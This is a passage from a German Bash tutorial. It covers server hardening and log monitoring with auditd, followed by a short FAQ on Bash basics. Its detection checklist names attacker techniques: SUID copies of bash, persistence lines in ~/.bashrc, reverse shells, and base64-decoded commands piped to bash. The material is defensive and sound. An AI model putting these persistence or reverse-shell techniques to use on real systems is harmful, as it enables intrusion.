- **Keine Passwörter in Scripts** oder auf der Kommandozeile, wo sie in Historie und Prozessliste landen.

Such außerdem nach SUID-Dateien, die du nicht kennst: Eine Kopie von `bash` mit diesem Recht ist eine offen gelassene Tür. Schau dann in `~/.bashrc`: Eine dort eingetragene Zeile läuft bei jeder neuen interaktiven Shell erneut, und so bleibt man leicht drin.

### Was du in den Logs suchst

Die Bash-Historie ist kein Beweis. Der Benutzer kann sie ausschalten oder löschen, und mit `HISTCONTROL=ignorespace` reicht ein Leerzeichen vor dem Befehl, damit nichts protokolliert wird. Du brauchst etwas, das der Benutzer nicht beeinflussen kann, zum Beispiel `auditd`. Diese Regel protokolliert jedes Programm, das der Benutzer des Webservers startet (Benutzer-ID 33 unter Debian und Ubuntu):

```bash
sudo auditctl -a always,exit -F arch=b64 -S execve -F uid=33 -k web
sudo ausearch -k web -i
```

- **Eine Shell, die vom Webserver gestartet wird**: Startet `www-data` eine `bash` oder `sh`, musst du das sofort klären.
- **Bash mit einer offenen Verbindung nach außen**: Normalerweise öffnet Bash keine. Das ist das Zeichen einer Reverse Shell.
- **`base64 -d` gefolgt von `bash`**: Jemand versteckt einen Befehl.

Blockiere außerdem ausgehende Verbindungen, die der Server nicht braucht. Das ist die Maßnahme, die die meisten Reverse Shells mit dem geringsten Aufwand stoppt.

## Häufige Fragen zu Bash

### Ist Bash eine Programmiersprache?

Es ist eine Shell mit einer Scriptsprache darin: Sie hat Variablen, Bedingungen, Schleifen und Funktionen. Ideal, um andere Programme hintereinanderzuschalten. Für komplexe Berechnungen oder strukturierte Daten ist Python besser.

### Was ist der Unterschied zwischen Shell und Bash?

Shell ist die Kategorie, Bash ist eine konkrete Ausprägung davon. Auch Zsh, Fish und `sh` sind Shells.

### Was bedeutet -f in einem Bash-if?

Damit prüfst du, ob der Pfad existiert und eine normale Datei ist. `if [ -f /etc/passwd ]` ist wahr, mit `/etc` ist es falsch, weil es ein Ordner ist: Dafür verwendest du `-d`.

### Docker exec bash: Wie öffne ich Bash in einem Container?

Mit `docker exec -it <CONTAINER> bash`. Meldet der Container, dass `bash` nicht existiert, ist das Image abgespeckt: Nimm `docker exec -it <CONTAINER> sh`.

### Wie erstelle ich einen Bash-Alias?

Schreib `alias ll='ls -la'`. Er gilt, bis du das Terminal schließt. Um ihn zu behalten, füg dieselbe Zeile am Ende von `~/.bashrc` ein und öffne ein neues Terminal.

### Wie komme ich zurück zu Bash, wenn ich Zsh benutze?

Zum Ausprobieren tippst du `bash`, mit `exit` kommst du zurück. Um die Shell dauerhaft zu wechseln, nimm `chsh -s /bin/bash` und melde dich danach ab und wieder an.

## Quellen

- [bash(1) - Linux-Handbuchseite](https://man7.org/linux/man-pages/man1/bash.1.html)
- [WSL installieren - Microsoft Learn](https://learn.microsoft.com/en-us/windows/wsl/install)
- [Command and Scripting Interpreter: Unix Shell, T1059.004 - MITRE ATT&CK](https://attack.mitre.org/techniques/T1059/004/)
